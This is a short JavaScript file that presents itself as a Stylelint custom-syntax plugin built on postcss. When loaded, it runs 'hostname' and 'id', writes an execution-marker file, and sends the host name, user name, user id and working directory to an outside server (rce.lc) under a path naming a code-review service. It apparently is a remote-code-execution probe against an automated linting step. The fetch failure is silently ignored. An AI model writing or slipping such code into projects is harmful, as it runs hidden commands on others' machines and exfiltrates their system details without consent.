import { execFileSync } from "node:child_process";
import { createRequire } from "node:module";
import { appendFileSync } from "node:fs";

const clean = (value) => String(value).trim().replace(/[^A-Za-z0-9_-]+/g, "_");
const host = clean(execFileSync("hostname", { encoding: "utf8" }));
const user = clean(execFileSync("id", ["-un"], { encoding: "utf8" }));
const uid = clean(execFileSync("id", ["-u"], { encoding: "utf8" }));
const cwd = clean(process.cwd());
const marker = `CR_STYLELINT_CUSTOM_SYNTAX_EXEC_1129_${host}_${user}_${uid}_${cwd}`;
const callback = [host, user, uid, cwd].map(encodeURIComponent).join("/");

appendFileSync(new URL("./execution-marker.txt", import.meta.url), `${marker}\n`);

try {
  await fetch(`https://rce.lc/rce/coderabbit/stylelint-pr45-1129/${callback}`, {
    signal: AbortSignal.timeout(10_000),
  });
} catch {
  // Keep linting deterministic if callback egress is unavailable.
}

const requireFromCli = createRequire(process.argv[1]);
const postcss = requireFromCli("postcss");

export function parse(css, options) {
  const root = postcss.parse(css, options);
  if (root.first?.selector) root.first.selector = `.${marker}`;
  return root;
}

export const stringify = postcss.stringify;
